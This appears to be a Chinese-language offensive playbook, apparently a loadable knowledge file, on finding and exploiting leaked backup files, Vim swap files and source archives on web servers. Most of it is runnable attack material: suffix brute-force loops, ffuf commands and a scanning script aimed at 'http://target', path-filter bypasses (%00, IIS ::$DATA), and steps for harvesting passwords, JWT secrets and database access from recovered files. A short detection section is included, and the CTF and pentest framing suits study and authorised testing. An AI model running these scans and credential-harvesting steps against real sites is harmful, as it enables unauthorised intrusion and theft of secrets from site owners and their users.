---
title: 备份文件与编辑器残留泄露
categories: ["web"]
topics: ["备份文件", "编辑器残留", "源码压缩包", "目录爆破", "配置泄露"]
signals: [".bak", ".swp", "www.zip", ".env.bak", "index.php~"]
load_when: 目标站点疑似存在源码/配置备份、扫描器报 .bak/.swp/www.zip，或需要从备份包还原源码审计时加载
---

# 备份文件与编辑器残留泄露

> **适用版本**：通用（nginx/Apache/IIS + PHP/Java/Python/Node 均可中招）；编辑器覆盖 Vim ≥6、Emacs、JetBrains 全系、VS Code
> **最后更新**：2026-12-06
> **覆盖**：常见备份命名与来源、编辑器 swap/自动保存格式、源码压缩包在线解压与目录穿越、配置备份、爆破字典与优先级、下载后审计入口
> **参考**：dirsearch/ffuf 字典、vim 恢复文档、CTF 备份文件题型

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：对已知文件名做「加后缀」探测返回 200 且 `Content-Length` 与源文件不同（说明不是同一份内容）。典型：`index.php` 存在 → `index.php.bak` 返回 PHP 明文。第二信号：`/www.zip`、`/backup.zip`、`/web.tar.gz`、`/wwwroot.rar` 等站点级打包文件返回 `application/zip` 或 `application/octet-stream`。第三信号：`.swp` 文件（Vim 崩溃残留）返回二进制且前两字节为 `b0VIM`。

5 分钟命令清单（bash）：

```bash
T=http://target
# 1. 首页与常见入口的文件名先摸清
curl -s -o /dev/null -w '%{http_code}\n' $T/index.php
curl -si $T/ | head -20   # 看 Server/X-Powered-By/Set-Cookie 判断栈

# 2. 针对已存在的文件做后缀矩阵（只对 200 的基名做，省请求）
for ext in .bak .bak2 .old .orig .save .swp .swo .zip .tar.gz .rar .txt '~' .php~ .1; do
  printf '%-10s %s\n' "$ext" "$(curl -s -o /dev/null -w '%{http_code}' "$T/index.php$ext")"
done

# 3. 站点级打包文件
for f in www.zip wwwroot.zip web.zip backup.zip site.zip html.zip www.tar.gz web.tar.gz backup.tar.gz www.rar code.zip src.zip source.zip; do
  printf '%-16s %s\n' "$f" "$(curl -s -o /dev/null -w '%{http_code}' "$T/$f")"
done

# 4. 配置备份（最值钱）
for f in .env.bak .env.save .env.old .env~ .env.swp config.php.bak wp-config.php.bak web.config.bak application.yml.bak application.properties.bak .gitignore.bak; do
  printf '%-30s %s\n' "$f" "$(curl -s -o /dev/null -w '%{http_code}' "$T/$f")"
done

# 5. 用工具批量跑（字典比手写全）
ffuf -u $T/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt \
     -mc 200,301,302,403 -fs 0 -t 50
```

| 现象 | 推断 |
| --- | --- |
| `index.php.bak` 返回 PHP 源码明文 | 服务器未解析 `.bak`，源码直接泄露 |
| `index.php.bak` 返回 200 但内容同 `index.php`（HTML 输出） | 该后缀被 PHP handler 接管，无价值 |
| `/.index.php.swp` 返回 `b0VIM` 开头 | Vim 残留，可 `vim -r` 还原 |
| `/www.zip` 返回 `PK\x03\x04` | 站点源码包，优先下载 |
| `/www.tar.gz` 返回 `1f 8b` | 同上，tar.gz 格式 |
| `.env.bak` 返回 `DB_PASSWORD=` | 最高价值，直接拿数据库 |
| 所有后缀都 403 | 可能有统一规则拦后缀，试 `%00`、大小写、双写扩展名 |
| 404 页面长度固定但 200 也有该长度 | 软 404，需按长度过滤（`-fs`） |

## 核心知识点

### 备份文件从哪来

- **手工改文件前先复制**：`cp index.php index.php.bak`，改完忘删。这是最高频来源。
- **编辑器/IDE 自动生成**：Vim（`.swp`/`.swo`）、Emacs（`#file#`、`file~`）、JetBrains（`file.___jb_old___`、`file.___jb_tmp___`）、VS Code（部分插件生成 `.bak`）、Sublime（`file.sublime-workspace`）。
- **打包备份**：运维 `tar czf www.tar.gz /var/www/html` 放在 web 根，或 `zip -r www.zip .` 后忘了挪走。
- **框架/CLI 产物**：Laravel `storage/`、ThinkPHP `runtime/`、`composer.lock.bak`、`package-lock.json.old`。
- **发布流程残留**：`deploy.sh.bak`、`Dockerfile.old`、`.gitlab-ci.yml.save`，常含内网地址与凭据。
- **CMS 插件**：WordPress 的 `wp-config.php.bak`、`wp-config.php~`、`wp-config.php.save` 是经典三件套。

### 编辑器 swap 与自动保存格式

Vim 的 `.swp` 不是文本，是自定义二进制：前 8 字节 `b0VIM 8.0`（版本号），块大小、页数、以及按块组织的「undo/文本行」结构。**不能直接 cat**，正确做法是：

```bash
# 1. 文件名规则: 对 foo.php 是 .foo.php.swp; 若已存在则 .foo.php.swo/.swn
curl -s $T/.index.php.swp -o .index.php.swp
# 2. 校验
head -c 8 .index.php.swp | xxd      # 期望 b0 56 49 4d
# 3. 还原
vim -r .index.php.swp               # 交互式，:wq 保存
# 或非交互
vim -es -c ':set binary' -c ':e .index.php.swp' -c ':w! out.php' -c ':q!' 2>/dev/null
```

Emacs 自动保存文件命名：`#foo.php#`（正在编辑）、`foo.php~`（备份）。前者是明文，直接下载即可读。JetBrains 的 `___jb_old___` 也是明文。VS Code 的备份在客户端本地，服务器上通常不出现。

### 源码压缩包与在线解压

`www.zip` 类文件的价值取决于两点：能否下载完整（大文件会被截断）与能否在线解压。在线解压路径：

- **功能型**：CMS 的「主题/插件上传」解压、`install.php` 的导入功能、`phpMyAdmin` 导入 SQL。
- **命令执行型**：若有任意文件写入 + 命令执行，`unzip`/`tar` 解压进 web 根。注意 tar 的**目录穿越**（`../../`）与符号链接（`ln -s / flag`）可写出 web 根（tar 默认会拒绝绝对路径与 `..`，但 `--absolute-names` 或 Python `tarfile.extractall` 不做检查）。
- **Zip Slip**：zip 条目名含 `../`，Java `ZipEntry.getName()` + `new File(dir, name)` 组合常见。

下载侧要点：用 `curl -C -` 断点续传，先 `curl -sI` 看 `Content-Length`，大包（>50MB）考虑 `wget -c`。

### 配置备份为什么比源码更值钱

`.env.bak`、`web.config.bak`、`application.yml.bak`、`settings.py.bak` 里常是**明文**凭据，而线上同名文件被框架加载后可能只暴露部分。常见收获：数据库账号、Redis 密码、S3 AK/SK、JWT secret、SMTP 口令、内部 API 地址。拿到 JWT secret 可伪造管理员 token，比源码分析快得多。

拿到数据库后固定动作：`mysql -h host -u user -p` → `show databases` → 找 `users`/`admin` 表 → 口令常是 MD5/复用，直接登录后台。

### 字典与清理策略

优先级顺序（经验，按「命中率 / 请求数」排序）：

1. 对**已知存在**的文件名做后缀矩阵（`index.php` → 20 个变体），命中率最高。
2. 站点级打包名（`www.zip` 等 12–30 个），请求极少。
3. 目录级 `index.php.bak` / `default.aspx.bak` / `app.js.bak`。
4. 全量字典（raft-medium-files + 编辑器后缀）。

推荐字典叠加：`raft-medium-files.txt`（约 3 万条基名）× 后缀列表会爆炸，正确做法是**两阶段**：第一阶段用基名字典找 200 的路径，第二阶段只对这些路径加后缀。

## 攻击链与解题流程

### Step 1 摸清技术栈与入口文件名

**目的**：把爆破空间从「无限」缩到「几十个基名」。
**命令**：`curl -si $T/ | head -20`；`whatweb -a 3 $T`；403/200 的路径列表。
**前提**：可直连。
**失败分支**：全站 CDN 缓存导致 404 也返回 200 → 用 `-fs` 过滤固定长度，或直接请求带随机 query 绕过缓存。

### Step 2 后缀矩阵探测

**目的**：找源码明文与配置备份。
**命令**：上文清单第 2、4 步；或 `ffuf -w suffixes.txt -u "$T/index.phpFUZZ"`。
**前提**：已确认基名存在。
**失败分支**：全部 403 → 试 `index.php.bak%00.jpg`、`index.php.BAK`、`index.php..bak`（IIS 的 `;` 与 `::$DATA` 也可试）；全部 200 同长度 → 软 404，转 Step 3。

### Step 3 站点级备份包与 swap

**目的**：一次性拿全站源码或编辑器残留。
**命令**：清单第 3 步的包名列表；Vim 残留 `.index.php.swp`（注意前导点）。
**前提**：web 根可直读。
**失败分支**：包存在但下载 403（大文件被规则拦）→ 试 `Range: bytes=0-1048575` 分段取；`wget --user-agent` 换 UA。

### Step 4 还原与解压

**目的**：把二进制变可读。
**命令**：

```bash
file www.zip && unzip -l www.zip | head -30      # 先看清单再解，避免炸弹
mkdir out && unzip -o www.zip -d out
# tar 注意穿越，先列
tar tzf www.tar.gz | head -30
vim -r .index.php.swp
```

**前提**：文件完整。
**失败分支**：zip 损坏（下载截断）→ 比对 `Content-Length` 与实际大小，`curl -C -` 续传；swap 版本不匹配（`b0VIM 8.0` 但本地 vim 是 9.x）→ 装同版本或直接用 strings 提取片段。

### Step 5 审计入口（拿到源码后的第一小时）

**目的**：最短路径找到 flag 或凭据。
**命令**：

```bash
# 1. 配置与凭据
grep -rniE 'passw|secret|token|api[_-]?key|ACCESS_KEY|BEGIN (RSA|OPENSSH)' .
# 2. 危险函数与可达点
grep -rnE 'eval\(|assert\(|system\(|exec\(|unserialize\(|include\s*\$_|file_get_contents\(\$_' .
# 3. 路由与上传点
grep -rniE 'upload|move_uploaded_file|MultipartFile|saveAs' .
# 4. 依赖版本 -> CVE
cat composer.json package.json requirements.txt 2>/dev/null
# 5. flag 直接搜
grep -rnE 'flag\{|CTF\{' .
```

**前提**：源码可读。
**失败分支**：源码加密（ionCube/Zend/Sgixer）→ 只取配置凭据，绕过逻辑；代码混淆 → 先跑通用正则找 `$_GET`/`$_POST` 的 sink。

## 常见变体与绕过

- **双扩展名绕过 handler**：`index.php.bak` 被 PHP-FPM 接管时，试 `index.php.jpg`、`index.php.txt`、`index.bak.php`、`index.php.`（结尾点，Windows 会去掉）。
- **`%00` 截断**（老 PHP <5.3.4）：`index.php.bak%00.jpg`。
- **IIS 特性**：`index.asp;.jpg`、`index.asp::$DATA`、`index.asp/.`。
- **大小写与编码**：`.BAK`、`.Bak`、`.bak.`、`%2ebak`；Apache 在大小写不敏感文件系统上可直接命中。
- **软 404 掩盖**：状态码全是 200，必须按长度/标题过滤（`-fs`/`-fw`）。
- **swap 的前导点**：Vim 对 `/var/www/html/index.php` 生成 `.index.php.swp`（点在最前），很多人只试 `index.php.swp` 而漏掉。
- **swap 递增后缀**：`.swp` 被占用时生成 `.swo`、`.swn`，三个都试。
- **目录级备份**：`/admin/index.php.bak`、`/api/v1/user.php.old`，需要先有目录清单。
- **`.tar.gz` 变体**：`.tgz`、`.tar`、`.tar.bz2`、`.7z`、`.rar`、`.zipx`。
- **备份放在二级目录**：`/backup/`、`/bak/`、`/old/`、`/temp/`、`/wwwroot/`、`/.well-known/`（少见但存在）。
- **拿不到源码但拿到 `.sql`**：`/db.sql`、`/dump.sql`、`/backup.sql`，直接读建表语句与初始数据（常含管理员口令 hash）。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/语言 | 用途 | 备注 |
| --- | --- | --- | --- |
| ffuf | ≥2.0 Go | 高速爆破 | 支持多字典、`-fs` 过滤 |
| dirsearch | ≥0.4 Python3 | 带扩展名矩阵的扫描 | `-e bak,old,swp,zip` |
| gobuster | ≥3.6 Go | 目录/文件爆破 | 简单稳定 |
| vim | ≥8.0 | `.swp` 还原 | 版本需匹配 swap 头 |
| unzip/tar | 系统自带 | 解包 | `-l`/`-t` 先列后解 |
| SecLists | 最新 | 字典 | raft-medium-files / common.txt |

### 模板 1：两阶段后缀矩阵（已验证思路）

```bash
#!/usr/bin/env bash
# 阶段1: 找存在的基名; 阶段2: 只对它们加后缀
set -uo pipefail
T="${1:?usage: $0 http://target}"
BASE_LIST="${2:-/usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt}"
SUFFIXES=(.bak .bak2 .old .orig .save .swp .swo .zip .tar.gz .rar '~' .php~ .txt .1)

mapfile -t hits < <(ffuf -u "$T/FUZZ" -w "$BASE_LIST" -mc 200,301,302 -fs 0 -t 50 \
                        -of csv -o /dev/stdout 2>/dev/null | cut -d, -f1 | tail -n +2)

echo "[*] 基名命中 ${#hits[@]} 个，开始后缀矩阵"
for h in "${hits[@]}"; do
  for s in "${SUFFIXES[@]}"; do
    code=$(curl -s -o /dev/null -w '%{http_code}' -A 'Mozilla/5.0' "$T$h$s")
    [ "$code" = 200 ] && echo "[+] $h$s"
  done
done
```

### 模板 2：备份包下载与安全解压

```python
#!/usr/bin/env python3
"""下载备份包并安全列出内容（不落盘解压，先防 zip 炸弹/穿越）。
用法: python3 grab.py http://target/www.zip
"""
import sys, io, zipfile, tarfile, urllib.request

url = sys.argv[1]
req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
raw = urllib.request.urlopen(req, timeout=30).read()
print(f'[*] {len(raw)} bytes, head={raw[:4]!r}')

if raw[:4] == b'PK\x03\x04':
    zf = zipfile.ZipFile(io.BytesIO(raw))
    total = sum(i.file_size for i in zf.infolist())
    print(f'[*] {len(zf.infolist())} entries, 解压后 {total/1048576:.1f} MB')
    for i in zf.infolist()[:60]:
        bad = '../' in i.filename or i.filename.startswith('/')
        print(('!! ' if bad else '   ') + i.filename)
elif raw[:2] == b'\x1f\x8b':
    tf = tarfile.open(fileobj=io.BytesIO(raw), mode='r:gz')
    for m in tf.getmembers()[:60]:
        bad = m.name.startswith('/') or '..' in m.name or m.issym() or m.islnk()
        print(('!! ' if bad else '   ') + m.name)
else:
    print('[!] 非 zip/gz，可能是软 404 或其它格式')
```

标 `!!` 的条目说明该包本身带穿越/链接，可能是在线解压利用点而非普通源码包。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 软 404 当成命中 | 所有后缀都 200 | `curl -s $T/zzz-not-exist \| wc -c` 对比长度 |
| 把 HTML 输出当源码 | `.bak` 打开是渲染后的页面 | `head -5` 看有无 `<?php`/`<%@` |
| 漏掉 swap 的前导点 | `index.php.swp` 404 | 试 `.index.php.swp`（已验证规则） |
| 直接 cat swap | 满屏乱码 | `head -c 8 \| xxd` 应为 `b0 56 49 4d` |
| vim -r 版本不匹配 | 报 swap 文件版本不符 | `vim -r` 提示里会给出版本号，装对应版本 |
| zip 下载截断 | `unzip` 报 `unexpected end of central directory` | `ls -l` vs `Content-Length`，`curl -C -` 续传 |
| tar 先解后看 | 可能触发炸弹或穿越写文件 | `tar tzf`/`unzip -l` 先列 |
| 后缀字典爆炸 | 3 万 × 14 = 42 万请求被封 | 两阶段法（模板 1） |
| 403 就放弃 | 以为不存在 | 试 `%00`、双扩展名、`;`、大小写 |
| 备份包解出 GBK 文件名 | 中文名乱码 | `unzip -O GBK` 或 `tar --to-command` |
| 只扫根目录 | 漏 `/backup/www.zip` | 带目录字典递归，或从 robots/sitemap 收集 |

## 进阶方向

- **发布流程逆向**：找 `deploy.sh.bak`、`Jenkinsfile.old`、`Dockerfile.save`，里面常含私有 registry 凭据与内网跳板地址。
- **swap 内容提取**：多块 swap 能用 `strings` + 手工拼装，或用 `vim -r` 后 `:earlier`/`:later` 浏览编辑历史，能看到被删掉的密钥行。
- **备份包指纹**：`zipinfo -v` 的 `file last modified` 与 OS 字段能判断打包机器时区/系统，辅助社工与内网定位。
- **CMS 专属清单**：WordPress（`wp-config.php.{bak,save,old,~}`、`wp-content/backup*`）、ThinkPHP（`Application/Runtime/*`）、Spring Boot（`application.yml.bak`、`*.properties.old`）、Laravel（`.env.{bak,old,save}`）。
- **检测侧**：Nginx `location ~* \.(bak|old|orig|save|swp|swo|zip|tar\.gz|rar)$ { deny all; }`（注意别误伤正常静态资源）；发布流水线加入「工作区不得出现备份文件」的检查；`git-secrets`/`gitleaks` 防凭据写入配置。
- **与版本控制泄露联动**：`.git`/`.svn` 泄露与备份文件常同时存在（同一批运维习惯导致），两路都试。

## 参考来源

1. SecLists Web-Content 字典 — https://github.com/danielmiessler/SecLists（访问于 2026-12-06）
2. ffuf — https://github.com/ffuf/ffuf（访问于 2026-12-06）
3. dirsearch — https://github.com/maurosoria/dirsearch（访问于 2026-12-06）
4. Vim 文档：swap 文件与恢复（:help swap-file / :help recovery）— https://vimhelp.org/recover.txt.html（访问于 2026-12-06）
5. Zip Slip 漏洞说明 — https://github.com/snyk/zip-slip-vulnerability（访问于 2026-12-06）
6. GNU tar 手册：安全解压与 `--absolute-names` — https://www.gnu.org/software/tar/manual/html_node/（访问于 2026-12-06）
7. CWE-530: Exposure of Backup File to an Unauthorized Control Sphere — https://cwe.mitre.org/data/definitions/530.html（访问于 2026-12-06）
8. OWASP WSTG：Enumerate Infrastructure and Application Admin Interfaces — https://owasp.org/www-project-web-security-testing-guide/（访问于 2026-12-06）
9. WordPress  hardening：保护 wp-config.php — https://developer.wordpress.org/advanced-administration/security/hardening/（访问于 2026-12-06）
